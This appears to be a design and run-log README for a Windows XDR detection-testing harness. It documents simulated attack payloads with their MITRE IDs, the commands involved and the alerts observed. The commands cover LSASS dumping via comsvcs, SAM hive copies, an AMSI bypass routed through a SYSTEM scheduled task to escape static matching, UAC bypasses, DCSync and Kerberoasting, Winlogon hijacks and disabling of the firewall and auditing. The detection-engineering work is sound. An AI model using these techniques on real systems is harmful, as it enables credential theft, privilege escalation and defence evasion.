Each payload follows the same contract as the rest of `payloads.py`: `execute(params)` returns fixed PowerShell that prints one compact JSON line, `cleanup(params)` removes what it created, and `judge(rc, out)` treats a blocked attempt as success. The only input is the validated run tag; every interpolated value goes through a single-quote escaper.

**Reversibility.** Actions that must not linger revert *inside* the payload when run standalone, and also restore in cleanup: the firewall is switched back on, the event channel re-enabled, the Everyone ACE removed, the portproxy rule deleted, and the previous wallpaper (and `WallpaperStyle`) restored. Inside a same-root chain, `firewall_disable`, `event_channel_disable` and `auditpol_disable` instead capture the original state and hold the change until chain cleanup restores it (so later chain actions observe the sustained tamper window). Files, scratch directories and tag-derived registry keys are removed by cleanup. `accessibility_backdoor` and `ifeo_debugger` set an IFEO `Debugger` value and **only that value** is deleted — an IFEO key that already existed for the image keeps its other values. `com_hijack` uses the scriptlet/`scrobj.dll` route (no compiler) under `HKCU\Software\Classes\CLSID\{<tag-derived GUID>}`, so cleanup cannot collide with a real CLSID.

**Two operational choices.** `cmstp` is started without `-Wait`: an unsigned INF can raise a consent prompt, and session 0 cannot answer one, so the payload fires it, waits 8 s, then ends the process. `portproxy` listens on `127.0.0.1:47099` because `47001` is the WinRM listener and would fail to bind.

**Session-0 caveat.** Builtins run under `wsmprovhost.exe` in session 0. Files, registry, WMI, DCOM, services, compilers, LOLBins and SMB behave normally; **screen capture, the low-level keyboard hook and the wallpaper change** may produce no visible output there. Those payloads still make the API call — the call is the telemetry — and the judge counts an empty or blocked result as an attempt, not a failure. Do not read a missing screenshot alert as a product gap until the story has been run from an interactive session.

All activity `expected_alerts` lists are **best-effort** Cortex/BTP wording and must be tuned after the first run, exactly like the P4 names above. `wmic` is absent on Windows 11 24H2+; `wmic_xsl` and `wmic_process_create` report "blocked" there rather than failing the step. The Tranche 2/3 lists were seeded from the tenant's 30-day alert inventory and still need the same first-run confirmation.

**Firing them.** They are dashboard stories: `GET /api/attack/stories` lists them and the XDR Attack screen starts one (`run_story_id`). Fire **one category per run** — every story is endpoint-only apart from the logon identity anchor — then check the tenant's alerts for the box and tune that category's `expected_alerts` before running the next. Use `prevention_probe=True` for `xdr_evasion2` and `xdr_persist_vectors`; a prevented action still counts as the detection and the payloads are reverted either way.

### Tranche 2 — detection-class coverage (`activities.py`)

Fourteen more payloads close the detector gaps the first live run exposed: the tenant alerts on scheduled tasks, privileged-group changes, file reputation, BITS and signed-binary proxy execution, and none of the original 25 payloads reached those analytics. All use only Windows binaries, so the Kickstarter stages nothing for them.

| id | Category | Payloads (technique) |
|---|---|---|
| `xdr_exec_proxy2` | Execution / Evasion | `wmic_process_create` (T1047), `mavinject_inject` (T1218.013), `installutil_proxy` (T1218.004), `regasm_proxy` (T1218.009), `masquerade_copy` (T1036.005) |
| `xdr_persist_events` | Persistence | `schtasks_persist` (T1053.005), `local_account_add` (T1136.001), `silent_process_exit` (T1546.012), `bits_job` (T1197) |
| `xdr_file_evasion` | Evasion / C2 / Execution | `auditpol_disable` (T1562.002), `bcdedit_recovery` (T1490), `pktmon_capture` (T1040), `certutil_urlcache` (T1105), `eicar_drop` (T1204.002) |

Notes that matter operationally:

- `wmic_process_create` uses `wmic.exe` from `C:\Windows\System32\wbem` (a bare `Test-Path` of `System32\wmic.exe` misses it) and wraps the batch in `cmd.exe /c`, because `Win32_Process.Create` needs an executable.
- `local_account_add` creates the account **and** adds it to `Administrators` in one step — the privileged-group add is the analytic the tenant runs ("User added to a Windows privileged group"). Cleanup removes both.
- `silent_process_exit` sets an IFEO `SilentProcessExit\MonitorProcess` **and** `GlobalFlag=0x200`, saves any prior `GlobalFlag`, and restores it; the IFEO key is only deleted when the payload created it empty.
- `installutil_proxy` / `regasm_proxy` compile with the .NET Framework v4 `csc.exe` and execute via the signed `InstallUtil.exe` / `RegAsm.exe`. If no compiler is present they report `compiled=false` with an explanation rather than scoring as a detector miss. InstallUtil writes a `<assembly>.InstallState` side file; cleanup removes it along with the source, DLL, PDB and marker.
- `eicar_drop` writes the canonical inert EICAR string and **leaves it** for the agent's local analysis (like the WildFire test PE); the next run deletes stale copies first.
- `auditpol_disable` captures the original Logon policy and reverts it immediately standalone or holds it until cleanup in a chain (same model as `firewall_disable` / `event_channel_disable`); `bcdedit_recovery` does the same for the recovery setting and removes its state file on restore. Failed restores are reported explicitly so cleanup can retry.
- `certutil_urlcache` serves its benign file from a loopback listener and verifies SHA-256 (no external network); `certutil_urlcache` and `pktmon_capture` clean up their output file; `bits_job` cancels its job.

### Tranche 3 — staged hacktools (`activities.py`)

Five payloads run tools the Kickstarter stages into `C:\ProgramData\LogSim\` (`EXTRA_TOOLS` → `Stage-ExtraTools`, mapped from the payload name inside `Stage-Tools`). The tool's arrival on disk is itself a detection class; running it adds the execution verdict.

| id | Category | Payload (technique) | Staged tool |
|---|---|---|---|
| `xdr_staged_tools` | Execution / Lateral | `psexec_local` (T1569.002) | `PsExec64.exe` (PsTools.zip) |
| | Discovery | `nmap_scan` (T1046) | `nmap\nmap.exe` + its DLLs (nmap-7.92-win32.zip — the last Windows zip) |
| | Collection | `archive_collected` (T1560.001) | `7zr.exe` |
| | Lateral Movement | `plink_auth` (T1021.004) | `plink.exe` |
| | Discovery | `winpeas_recon` (T1082) | `winPEASx64.exe` (GitHub release) |

A payload whose tool is **not staged** prints `{"missing":true}` and its judge returns **False** with a detail that says to run the Kickstarter. That is deliberate: a missing tool must never look like a detector miss. Tool downloads are non-fatal in the Kickstarter, so an offline box still completes provisioning. `psexec_local` deletes the `PSEXESVC` service in cleanup; the others remove their report/archive files.

**First run, 2026-11-24 (`xdr_exec_lolbins`).** Preflight green, prevention probe clean, all seven steps executed and cleaned up, 44 alerts / 9 distinct names on `windows10-workstation1`. Attribution:

| Payload | Alert observed |
|---|---|
| `cmstp_inf` (T1218.003) | LOW **"Microsoft Connection Manager Profile Installer loads a file from the users to temporary folder"** — description keys on `CMSTP.exe` + a `*users*`/`*temp*` target path |
| `wmic_xsl` (T1220) | HIGH **"Script Activity - …"** — description says *"The WMIC utility attempts to execute script code via an XSL stylesheet"* |
| `certutil_decode` (T1140) | MEDIUM **"Encoded information using Windows certificate management tool"** (twice) |
| `csc_compile` (T1027.004) | MEDIUM **"Possible malicious .NET compilation started by a commonly abused process"** |
| `cscript_vbs` (T1059.005) | **no distinct alert** — see the scoring note below |
| `rundll32_shellexec` (T1218.011) | **no distinct alert** in this run — the child ran, but only generic process telemetry was produced. Treat T1218.011 as a detection gap to re-check before promising an alert name. |

Those exact names are now the leading `expected_alerts` entries for the techniques that alerted. Two scoring cautions: the alert name carries a **variable numeric suffix** (`Script Engine Activity - 2648924857`), so match on the prefix; and — verified on the 2026-11-25 run — the **"Script Engine Activity"** alerts this box produces are the **executor's own wrapper**, `cmd /c powershell -NoProfile -File C:\Users\Public\xdr_<hash>.ps1` (technique `T1059.001`, `initiator_cmd` shows the `xdr_*.ps1` path), one or more per step. They are harness noise, **not** a cscript/T1059.005 detection: a 24-hour query for `mitre_attack_technique contains "T1059.005"` on this host returned zero rows. Score a story by its payload's own process/technique, not by host + time window.

**Second run, 2026-11-25 (`xdr_exec_proxy2`).** Preflight green, prevention probe clean, all six steps executed and cleaned up (`wmic_process_create`, `mavinject_inject`, `installutil_proxy`, `regasm_proxy`, `masquerade_copy`). Attribution:

| Payload | Alert observed |
|---|---|
| `mavinject_inject` (T1218.013) | HIGH **"Evasion Technique - 1720575843"** — says *"Process injection attempt by the Microsoft Application Virtualization utility (mavinject.exe) into another process"*; maps to `T1055` + `T1218.013` |
| `masquerade_copy` (T1036.005) | MEDIUM **"Execution of significantly renamed lolbin"** — names `logsim-<tag>-svchost.exe`, same hash as `cmd.exe`; maps to `T1036.003` |
| `wmic_process_create` (T1047) | **no alert on the story run** — the first version passed `cmd.exe /c "<bat>"` as one token with an embedded `/c`, which `wmic` read as a *verb switch* (`Invalid Verb Switch`, rc 44506) and never created the child. Fixed; a standalone confirmation run then produced LOW **"WmiPrvSe.exe Rare Child Command Line"** (from a `notepad.exe` child in the probe, not the final batch child). |
| `installutil_proxy` (T1218.004) | **no alert — but the payload had not run.** Follow-up with the agent out of the way (2026-11-26) showed `compiled=false`: csc was invoked with `/target:exe` on a class with no `Main` (CS5001). Fixed to `/target:library`; it now compiles, runs and creates its marker. **Re-run 2026-11-30 with the agent on:** it compiles and executes, but still produces no InstallUtil-specific analytic — treat T1218.004 as a gap. |
| `regasm_proxy` (T1218.009) | **no alert — and the payload had not run either.** `[Guid("{…}")]` is rejected by csc (CS0647, braces not allowed); the source now gets the brace-less form while the registry key keeps the braces. Compiles and invokes `ComRegisterFunction` now. **Re-run 2026-11-30:** executes, no RegAsm-specific analytic — treat T1218.009 as a gap. |

So the earlier "detection gap" call for T1218.004/T1218.009 was **wrong**: nothing executed. This is exactly why the payload reports `compiled`/`marker_created` and not just `executed` — a silent compile failure must not be scored as a detector miss. `silent_process_exit` is a partial case: the registry half is real and scored ("Manipulation of the MonitorProcess Registry key"), but the kernel never raised the silent-exit notification on this Win10 19045 box even for a self-exiting child (`whoami`, `ping`), so the monitor-process launch is unverified and the payload now says "configured", not "ran".

**Third run, 2026-11-25 (`xdr_persist_events`).** All five steps OK and cleaned up. Every Tranche-2 persistence payload scored, each with a distinct analytic:

| Payload | Alert observed |
|---|---|
| `schtasks_persist` (T1053.005) | LOW **"Uncommon local scheduled task created"** |
| `local_account_add` (T1136.001) | LOW **"Uncommon net localgroup administrators command execution"** — the privileged-group add, not the `net user /add` |
| `silent_process_exit` (T1546.012) | MEDIUM **"Manipulation of the MonitorProcess Registry key"** |
| `bits_job` (T1197) | MEDIUM **"Bitsadmin.exe persistence using command-line callback"** |

`local_account_add` is deliberately one step (create **and** add to `Administrators`) because that group-add is what this tenant scores; cleanup removes both. The `silent_process_exit` payload sets both `SilentProcessExit\MonitorProcess` and `GlobalFlag=0x200` — the analytic keys on the `MonitorProcess` value, so the `GlobalFlag` half is not required for the alert but is what makes the exit actually run the monitor.

**Fourth run, 2026-11-25 (`xdr_file_evasion`).** All six steps OK; `auditpol` and `bcdedit` reverted inside their payload, `pktmon`/`certutil` cleanup removed their files, EICAR was left for analysis. One alert:

| Payload | Alert observed |
|---|---|
| `eicar_drop` (T1204.002) | HIGH **"File Drop - 3732557733"** — the inert EICAR write; the agent did **not** quarantine it (Defender RTP is off on this box), so this is a file-write detection, not a malware verdict |
| `auditpol_disable` (T1562.002) | **no alert** |
| `bcdedit_recovery` (T1490) | **no alert** (recovery was disabled and re-enabled within ~2 s, then read back as `Yes`) |
| `pktmon_capture` (T1040) | **no alert** |
| `certutil_urlcache` (T1105) | **no alert** — `certutil -urlcache -f` did not score; the tenant's certutil analytic fires on `-decode`/`-encode` (see `certutil_decode`), not a plain download |

So T1040/T1490/T1562.002(Logon-auditpol)/T1105 are **gaps on this tenant as configured**. A plain `certutil -urlcache` is not the same detection as `certutil -decode`; do not conflate them in a scorecard.

**Fifth run, 2026-11-25 (`xdr_staged_tools`).** All five staged tools present in `C:\ProgramData\LogSim` and all five steps OK; `PSEXESVC`, the scratch dirs and the archive were removed in cleanup.

| Payload | Alert observed |
|---|---|
| `psexec_local` (T1569.002) | LOW **"PsExec was executed with a suspicious command line by a LOLBIN"** (`target = PsExec64.exe` from `C:\ProgramData\LogSim`) and LOW **"Elevation to SYSTEM via service creation"** (says PsExec64 created `PSEXESVC`) |
| `winpeas_recon` (T1082) | LOW **"Rare binary connected to a rare external host"** — winPEAS phoned home to `tools.hacktricks.wiki`; this is winPEAS-specific, so it is set on the **step**, not on the shared T1082 catalog row |
| `nmap_scan` (T1046) | **no alert** — a localhost-only connect scan does not trip the network "Suspicious port scan" analytic; that needs a sweep across hosts/ports |
| `archive_collected` (T1560.001) | **no alert** |
| `plink_auth` (T1021.004) | **no alert** — `plink -batch` to `127.0.0.1:22` (nothing listening) produced no scored network event |

Staging notes: `nmap` is staged as a portable **tree** at `C:\ProgramData\LogSim\nmap\nmap.exe` (a lone `nmap.exe` copied out of the zip fails to start with `STATUS_DLL_NOT_FOUND`, 0xC0000135); `PsExec64`, `7zr`, `plink` and `winPEASx64` are single files. The `Stage-ExtraTools` `dir` branch and the 7.92 zip URL are the fixes that came out of the first staging attempt (the 7.95 zip is 404 — nmap ships only a setup.exe after 7.92).

**Sixth run, 2026-11-30 (`xdr_exec_proxy2`, agent re-enabled).** All six steps OK and cleaned up. The re-run confirms the .NET payloads execute and settles their verdicts:

| Payload | Alert observed |
|---|---|
| `mavinject_inject` (T1218.013) | HIGH **"Evasion Technique - 1720575843"** — same analytic as the second run |
| `masquerade_copy` (T1036.005) | MEDIUM **"Execution of significantly renamed lolbin"** — same as the second run |
| `wmic_process_create` (T1047) | **no alert on the story run** again; the child ran. The `WmiPrvSe.exe Rare Child Command Line` analytic seen earlier needs a different child/context. |
| `installutil_proxy` (T1218.004) | **no InstallUtil-specific alert** — compiled and ran (`compiled:true`, marker), but the only analytic near it was the shared MEDIUM **"Possible malicious .NET compilation started by a commonly abused process"** (T1027.004) from the `csc` half |
| `regasm_proxy` (T1218.009) | **no RegAsm-specific alert** — same shared compilation analytic |

**Harness-noise caveat (second confirmed source).** The executor stages each built-in step with its own `cmd /c certutil -f -decode C:\Users\Public\xdr_<hash>.b64 C:\Users\Public\xdr_<hash>.ps1`. That can raise MEDIUM **"Encoded information using Windows certificate management tool"** (T1140/T1027.013) even when the step has nothing to do with `certutil`. Attribute it by `initiator_cmd`: a `xdr_*.b64` source is the harness; a `logsim-*.b64` source is the `certutil_decode` payload. Score a story by its payload's own process/technique, not by host + time window.

### Tranche 4 — credential access and indirect execution (`activities.py`)

Four detector gaps that no earlier story reached, run as the `xdr_cred_proxy` story:

| Payload | Technique | What it does |
|---|---|---|
| `sam_hive_dump` *(existing builtin)* | T1003.002 | `reg.exe save` of SAM/SYSTEM/SECURITY, deleted immediately |
| `esentutl_copy` | T1003.003 | `esentutl /y /vss` copies the **live SAM hive** through VSS (the `ntds.dit` analogue on a workstation); if the hive copy is refused it falls back to a scratch `.edb` |
| `msdt_diag` | T1218 | `msdt.exe -id PCWDiagnostic -skip yes` launches a diagnostic package (signed-binary proxy) |
| `pcalua_forfiles` | T1202 | `pcalua.exe -a cmd.exe -c …` and `forfiles /c "cmd /c …"` each run a child |

Notes:

- T1003.002 already existed as `sam_hive_dump` in `payloads.py` (`xdr_cred_theft`); Tranche 4 **reuses** it rather than shipping a second `reg save` payload that would trip the same analytic.
- **MSDT has no dedicated ATT&CK sub-technique** — `T1218.007` is Msiexec, not MSDT. The step maps to the parent `T1218` (System Binary Proxy Execution) to stay accurate.
- `esentutl /y /vss` now points at `C:\Windows\System32\config\SAM` (the workstation analogue of `ntds.dit`) and reports `copied:true` plus the byte count; on a domain controller the same payload could point at `C:\Windows\NTDS\ntds.dit`. A refused hive copy falls back to a scratch `.edb` and reports `fallback_copied`, so a blocked copy is never silently scored as a detector miss.
- `forfiles` requires the whole child command (`cmd /c …`) inside its `/c` string; a bare `/c …` is executed as a program name and fails ("The system cannot find the file specified").
- `msdt` may stay running (a diagnostic UI); the payload waits 8 s, records `exited`, then kills it. No artifacts are left, so its cleanup is a no-op.
- Box instrumentation applied 2026-11-26 for event-driven attribution: Security log **1 GB**, **Process Creation (4688) success+failure with command line**, and **PowerShell script-block logging** enabled. These are persistent lab settings, not per-run artifacts.

**Live run, 2026-11-30 (`xdr_cred_proxy`).** All five steps OK, cleanup rc=0. The hive dump is the strongest detector in the whole module so far:

| Payload | Alert observed |
|---|---|
| `sam_hive_dump` (T1003.002) | LOW **"Dumping Registry hives with passwords"** (T1003); HIGH **"Uncommon sensitive registry hive dump by reg.exe lolbin process which was executed by rare causality process"** (once each for SAM and SECURITY); HIGH **"Credential Gathering - 238881747"**; HIGH **"SYNC - Credential Gathering - 1082701410"** (twice) |
| `pcalua_forfiles` (T1202) | MEDIUM **"Indirect command execution using the Program Compatibility Assistant"** (`target = pcalua.exe`); `forfiles` produced no distinct alert |
| `esentutl_copy` (T1003.003) | **no alert on the first run** — the scratch `.edb` copy ran. Retargeted at the live SAM hive and re-probed 2026-12-03: `copied:true` (65,536 bytes) and **four HIGH alerts** — "Uncommon filesystem registry SAM hive access by a lolbin actor in a shadow copy folder", "Uncommon creation or access operation of sensitive shadow copy by a high-risk process", and two "Credential Gathering Protection" analytics (T1003.002). The earlier gap was the target file, not the detector. |
| `msdt_diag` (T1218) | **no alert** — `msdt.exe` launched (PID recorded), no analytic |

The five observed names now lead the T1003.002 `expected_alerts`; T1202 leads with the pcalua analytic; T1003.003 leads with the SAM/shadow-copy names. Keep T1218 (MSDT) as a documented gap rather than promising a name.

### Tranche 5 — service execution, signed-binary proxy, Winlogon persistence (`activities.py`)

Four more detector classes, run as the `xdr_service_proxy` story:

| Payload | Technique | What it does |
|---|---|---|
| `sc_service_exec` | T1543.003 | `sc.exe create` a LocalSystem service whose `binPath` runs a batch marker, `sc start`, verify the marker, then `sc stop` / `sc delete` |
| `odbcconf_regsvr` | T1218.008 | `odbcconf /s /a {REGSVR C:\Windows\System32\scrrun.dll}` invokes `DllRegisterServer` through a signed Microsoft binary |
| `msiexec_web` | T1218.007 | `msiexec /q /i http://example.com/logsim-<tag>.msi` attempts a remote install (the attempt is the telemetry; the package is not a valid MSI) |
| `winlogon_shell` | T1547.004 | Points Winlogon `Shell` and `Userinit` at marker commands, reads them back, then restores both values from a saved copy |

Notes:

- `sc create` already existed as `new_service` (used by `xdr_persistence_sweep`), but it only creates. `sc_service_exec` adds **start + marker verification**, which is what produces the service-execution telemetry. It is a separate payload so the older story keeps its create-only semantics.
- **`odbcconf` must be run with `/s`.** Without it the process opens a modal error dialog and never returns in session 0 — the first live run blocked for 15 minutes until the process was killed. With `/s` it exits in ~2 s. `scrrun.dll` is registered in place (idempotent); registering a copy would repoint the system CLSIDs at a file the cleanup deletes. The payload reports `invoked`, `rc` and `registered` separately, because the analytic keys on the invocation, not on a successful registration.
- `msiexec /i <http URL>` is deliberately not backed by a real MSI: the URL returns a non-MSI body, msiexec exits with `1619` (package could not be opened), and the remote-install command line is still the detection. Nothing is installed, so cleanup is a no-op.
- Winlogon `Shell`/`Userinit` are restored **twice**: immediately inside `execute` (the box never stays in the modified state) and again in `cleanup` from a `.prev` JSON file, which also preserves the original value kind (`String` vs `ExpandString`) without expanding `%…%`. If either restore fails the judge says so loudly instead of reporting a clean run.

**Live run, 2026-12-03 (`xdr_service_proxy`).** All five steps OK and cleaned up; the Winlogon values were byte-identical to baseline afterwards:

| Payload | Alert observed |
|---|---|
| `sc_service_exec` (T1543.003) | LOW **"LOLBIN process executed with a high integrity level"** (`initiator_cmd = sc.exe start logsim-…-svc`, target `cmd.exe`); LOW **"Multiple alerts of different MITRE tactics were seen"**. No separate "service created" name fired. |
| `odbcconf_regsvr` (T1218.008) | HIGH **"Uncommon execution of ODBCConf to load dll directly"** and HIGH **"Evasion Technique - 3048798454"** — both fired while the process was still blocked on the dialog, confirming the analytic is command-line driven |
| `msiexec_web` (T1218.007) | HIGH **"Malicious Installer - 2216858168"** (msiexec exit `1619`) |
| `winlogon_shell` (T1547.004) | HIGH **"Malicious Registry Operation - 3774858619"** — the analytic names `Userinit` specifically |

All four observed names now lead their catalog rows. The odbcconf payload was re-probed on its own after the `/s` fix (2 s, `invoked:true`, `rc:-10`, `registered:false`) to confirm it no longer stalls.

### Tranche 6 — LSASS via comsvcs and AMSI bypass (`activities.py`)

Two more builtins, run as the `xdr_comsvcs_lsass` and `xdr_amsi_bypass` stories:

| Payload | Technique | What it does |
|---|---|---|
| `comsvcs_minidump` | T1003.001 | Finds `lsass.exe`, runs `rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <pid> <dump> full` through `cmd.exe` (child output to NUL), waits for **process exit** (not file creation), records the dump size, then deletes the dump. Cleanup deletes it again. |
| `amsi_bypass` | T1562.001 | Writes a base64 wrapper, registers a one-shot **SYSTEM scheduled task**, and runs it so the child patches `AmsiUtils.amsiInitFailed` outside the WinRM process tree. The wrapper marks "ran" before the encoded child, so the payload reports whether the child started (the agent kills it at the patch) or never launched. Cleanup deletes the task and wrapper. |

Notes:

- The comsvcs command already ran as Atomic T1003.001 test 2 inside `xdr_ransomware`/`xdr_intrusion`; this makes it a first-class payload with its own judge and cleanup, and removes the Atomic dependency for that detector.
- The comsvcs wait loop must key on **process exit**. `comsvcs` creates the dump at 0 bytes before writing, so a `Test-Path` break killed `rundll32` mid-dump and always left an empty file.
- `rundll32` is launched through `cmd /c … >nul 2>&1`: a bare `Start-Process` child inherits the WinRM stdout handle, and `run_ps` then never sees EOF even after the script finishes.
- **AMSI must run outside the WinRM tree.** Patching `AmsiUtils.amsiInitFailed` works (`before=False → after=True`), but the agent terminates any process tree that runs it and the WinRM call returns `rc=3225419877` (`0xC0400005`) with no stdout — direct patch, `.ps1` child, `-EncodedCommand` child and fire-and-forget child all lost the result. The parent script now contains only the **base64** child (so it is not statically matched), and Task Scheduler starts the child detached; the parent survives and reports. The child is still killed at the patch, which is the detection.
- The detached task adds a LOW **"Uncommon local scheduled task created"** (T1053) alert alongside the bypass alert. It is a side effect of the delivery, not a separate story step.

**Live run, 2026-12-03 (`xdr_comsvcs_lsass`).** Both steps OK, dump 77,895 bytes then deleted, cleanup rc=0. Observed:

| Payload | Alert observed |
|---|---|
| `comsvcs_minidump` (T1003.001) | HIGH **"Memory dumping with comsvcs.dll"** (T1003/T1003.001; one row target `cmd.exe`, one target `rundll32.exe`); HIGH **"Credential Gathering Protection - 446170513"** (T1003.001, LSASS suspend); MEDIUM **"LSASS dump file written to disk"** (T1003) |

All three names are in the T1003.001 `expected_alerts` (the comsvcs name is now explicit).

**Live run, 2026-12-03 (`xdr_amsi_bypass`).** Both steps OK; the wrapper ran, the child was terminated at the patch, cleanup rc=0. Observed:

| Payload | Alert observed |
|---|---|
| `amsi_bypass` (T1562.001) | HIGH **"Protection Against Security Measures Bypass Techniques - 4026899145"** and **"- 155172943"** (tagged T1059.001, description "Suspicious script engine activity", initiator `cmd.exe /c …logsim-<tag>-scan.cmd`); LOW **"Uncommon local scheduled task created"** (T1053) from the detached task |

The bypass name now leads the T1562.001 `expected_alerts`. Its technique tag is T1059.001, so the scorecard matches the row **by name** rather than by MITRE id — the generic descriptor is why the name is the only reliable needle.

### Tranche 7 — chain-native persistence, trust and privilege escalation (`activities.py`)

Five builtin payloads designed to compose cleanly into one same-root PowerShell chain step (and usable standalone). They follow the same contract as the rest — fixed reviewed scripts, one compact JSON line, explicit outcome fields, a `judge`, and idempotent cleanup — and add the missing catalog rows `T1546.007`, `T1546.013` and `T1553.004` (T1547.001 and T1548.002 already existed).

| Payload | Technique | What it does |
|---|---|---|
| `registry_run_key` | T1547.001 | Writes a tag-derived `LogSim-<tag>-Run` value under `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` pointing at a benign marker-writing command, reads the value back to verify it, runs the command, and reports `key_set` / `marker_created`. Cleanup removes the value from `Run` and `RunOnce` and deletes the marker. |
| `powershell_profile_persist` | T1546.013 | Saves the existing `Documents\WindowsPowerShell\profile.ps1` (or records that it was absent), appends a benign marker command, launches a child `powershell.exe` without `-NoProfile` so the profile loads, then restores/removes the profile immediately. Cleanup restores from the backup/state and deletes the marker, backup and state files. |
| `fodhelper_uac_bypass` | T1548.002 | Writes the `HKCU\Software\Classes\ms-settings\Shell\Open\command` default command plus `DelegateExecute`, launches `fodhelper.exe` so it auto-elevates the benign marker command, then reports whether the marker appeared. Cleanup deletes the `ms-settings` key and marker only when its `LogSimTag` (or exact default command) matches this run, so a pre-existing key is never overwritten. |
| `root_ca_install` | T1553.004 | Creates a benign self-signed Root CA in `Cert:\CurrentUser\My`, exports the `.cer`, installs it into `Cert:\LocalMachine\Root` (with `certutil -f -addstore root` fallback), checks presence and builds an `X509Chain` with revocation checks disabled. If installation fails, the cert and `.cer` are rolled back immediately; when installed, cleanup removes matching certs from `CurrentUser\My`, `CurrentUser\Root`, `LocalMachine\Root` and `LocalMachine\My` and deletes the `.cer`. |
| `netsh_helper_dll` | T1546.007 | Compiles a tiny benign C# helper DLL with `csc.exe /target:library` (falling back to a copy of the signed `version.dll`) under `C:\Users\Public\Downloads`, registers it with `netsh.exe add helper`, confirms the `HKLM\SOFTWARE\Microsoft\NetSh` entry and invokes `netsh interface show interface` to load helpers. Cleanup runs `netsh delete helper` and removes matching NetSh registry values plus the `.dll`/`.cs` artifacts. |

Notes:

- **Target elevation matters.** The box is normally prepped with `LocalAccountTokenFilterPolicy=1`, so WinRM steps run with a full admin token: `Import-Certificate Cert:\LocalMachine\Root` and `netsh add helper` succeed there. Unelevated runs fail gracefully (reported as `blocked/failed` by the judge): `root_ca_install` rolls back its cert and `.cer` immediately, and cleanup removes the staged helper DLL/source.
- **No user-root UI hang.** `root_ca_install` deliberately installs into `LocalMachine\Root` first rather than `CurrentUser\Root`; importing into the user Root store can raise a modal Security Warning dialog in an interactive session and block. `fodhelper_uac_bypass` and `root_ca_install` are still best-effort probes — a Defender/agent block is a detection, not a script error.
- **Profile edits are restored inside execute** as well as in cleanup, so the profile is not left modified while the run continues.
- **Stories:** `xdr_persistence_chain` (one-root chain over the four persistence/trust payloads above) and `xdr_uac_fodhelper` (standalone Fodhelper UAC bypass). Pre-existing WIP (`lolbin_elevated_powershell`/`lolbin_svc_powershell` payloads, `xdr_lolbin_highint*` stories, the T1548 catalog row) is untouched and excluded from the stable counts above.
- **Offline check:** `python _local_validation/xdr_chain_check.py` covers registration, param validation, composed execute/cleanup script parsing, cleanup JSON shape, both new stories, hand-off/concurrency/tamper chains and dry-run orchestration/cleanup for all five payloads.

### Tranche 8 — deeper single-host stories (`activities.py`)

Nineteen more builtin payloads deepen the same-root chain model, exercised by three new single-host stories plus an in-place upgrade of `xdr_ransomware`. Every payload follows the same contract as the rest — fixed reviewed scripts, one compact JSON line, explicit outcome fields, a `judge`, and idempotent cleanup — and uses the same one-root chain execution described above.

| id | Story arc (same-root chain after the T1033 whoami step) | Network half |
|---|---|---|
| `xdr_ransomware` (upgraded) | `certutil_urlcache` (T1105) -> `staged_exec` (T1204.002, hand-off-verified) -> `procdump_lsass` (T1003.001) -> `firewall_disable` (T1562.004, sustained) -> `vss_shadow_delete` (T1490, net-zero) -> `bcdedit_recovery` (T1490, sustained) -> `backup_service_stop` (T1489, sustained) -> `ransomware_sim` (T1486) | synthetic leak exfil on the final action to `ransom-leak-drop.top` (Zscaler `data_exfil` + firewall `C2_EGRESS`, PAN derived) |
| `xdr_dpapi_harvest` | `procdump_lsass` (T1003.001) -> `sharpdpapi` (T1555.004) -> `sharpchrome` (T1555.003) -> `cred_store_enum` (T1555.004) -> `archive_collected` (T1560.001) | synthetic exfil on the final action to `browser-creds-drop.net` (Zscaler `data_exfil` + Infoblox `DNS_TUNNEL` + firewall `C2_EGRESS`, PAN derived) |
| `xdr_kerberos_ad` | `sharphound_recon` (T1087.002) -> `domain_trust_recon` (T1482) -> `domain_group_enum` (T1069.002) -> `rubeus_kerberoast` (T1558.003) -> `rubeus_asreproast` (T1558.004) -> `rubeus_ticket` (T1550.003) -> `mimikatz_dcsync` (T1003.006) -> `whisker_shadow_cred` (T1098) -> `certify_adcs` (T1649) | endpoint-only |
| `xdr_privesc_toolkit` | `uac_computerdefaults` (T1548.002) -> `uac_sdclt` (T1548.002) -> `uac_silentcleanup` (T1548.002) -> `cmstp_inf` (T1218.003) -> `printspoofer_token` (T1134.001) -> `godpotato_token` (T1068) -> `service_registry_perms` (T1574.011) -> `unquoted_service_path` (T1574.009) | endpoint-only |

New payloads:

| Payload | Technique | What it does |
|---|---|---|
| `backup_service_stop` | T1489 | Captures the VSS service start mode/running state, sets it disabled and stops it; holds the change until chain cleanup in a chain (immediate revert standalone). Cleanup restores the captured state and removes the state file. |
| `sharpdpapi` | T1555.004 | Runs staged SharpDPAPI `machinetriage` and summarizes the output in memory only (never writes secrets to disk). Reports `missing` if unstaged. |
| `sharpchrome` | T1555.003 | Runs staged SharpChrome `logins` and summarizes output in memory only. Reports `missing` if unstaged. |
| `sharphound_recon` | T1087.002 | Runs staged SharpHound Default collection into a per-tag output directory (removed in cleanup), summarizes in memory, and records `domain_joined`. Off-domain failure is handled gracefully; reports `missing` if unstaged. |
| `domain_trust_recon` | T1482 | `nltest /domain_trusts /all_trusts` and `/dclist` trust/DC discovery, read-only. |
| `domain_group_enum` | T1069.002 | `net group` enumeration of Domain Admins, Enterprise Admins and domain groups, read-only. |
| `rubeus_kerberoast` | T1558.003 | Runs staged Rubeus `kerberoast`; TGS output is inspected in memory only. Reports `missing` if unstaged. |
| `rubeus_asreproast` | T1558.004 | Runs staged Rubeus `asreproast`; output is inspected in memory only. Reports `missing` if unstaged. |
| `rubeus_ticket` | T1550.003 | Runs staged Rubeus `klist` to enumerate the Kerberos ticket cache (Pass-the-Ticket prep), read-only. Reports `missing` if unstaged. |
| `mimikatz_dcsync` | T1003.006 | Runs staged Mimikatz `lsadump::dcsync` for `krbtgt`; output is inspected in memory only and fails gracefully off-domain. Reports `missing` if unstaged. |
| `whisker_shadow_cred` | T1098 | Runs staged Whisker for a read-only list of this computer's `msDS-KeyCredentialLink` values (Shadow Credentials prep). Reports `missing` if unstaged. |
| `certify_adcs` | T1649 | Runs staged Certify `find /vulnerable` to enumerate ADCS certificate templates, read-only. Reports `missing` if unstaged. |
| `uac_computerdefaults` | T1548.002 | Writes the `HKCU\Software\Classes\ms-settings\Shell\Open\command` hijack, launches `computerdefaults.exe` to run the benign marker command, then removes the key and marker immediately and in cleanup. |
| `uac_sdclt` | T1548.002 | Writes the `HKCU\Software\Classes\Folder\shell\open\command` hijack, launches `sdclt.exe /K`, then removes the key and marker immediately and in cleanup. |
